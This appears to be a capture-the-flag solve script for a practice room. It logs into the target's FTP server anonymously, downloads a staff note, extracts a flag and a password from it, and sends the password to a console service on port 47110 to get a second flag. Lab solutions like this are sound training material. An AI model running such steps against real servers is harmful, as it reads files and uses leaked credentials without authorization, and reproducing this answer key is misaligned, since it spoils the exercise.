"""SPOILERS. Solves the room: python solve.py http://<machine>"""
import ftplib
import io
import re
import socket
import sys
import urllib.parse

host = urllib.parse.urlsplit(sys.argv[1]).hostname

with ftplib.FTP(host, timeout=15) as ftp:
    ftp.login()
    note = io.BytesIO()
    ftp.retrbinary("RETR for-the-staff/moving-day.txt", note.write)
note = note.getvalue().decode()
print(re.search(r"pwnlabs\{\w+\}", note)[0])
word = re.search(r"^    (\S+)$", note, re.M)[1]

with socket.create_connection((host, 47110), 15) as console:
    console.sendall(word.encode() + b"\n")
    answer = b""
    while data := console.recv(4096):
        answer += data
print(re.search(r"pwnlabs\{\w+\}", answer.decode())[0])
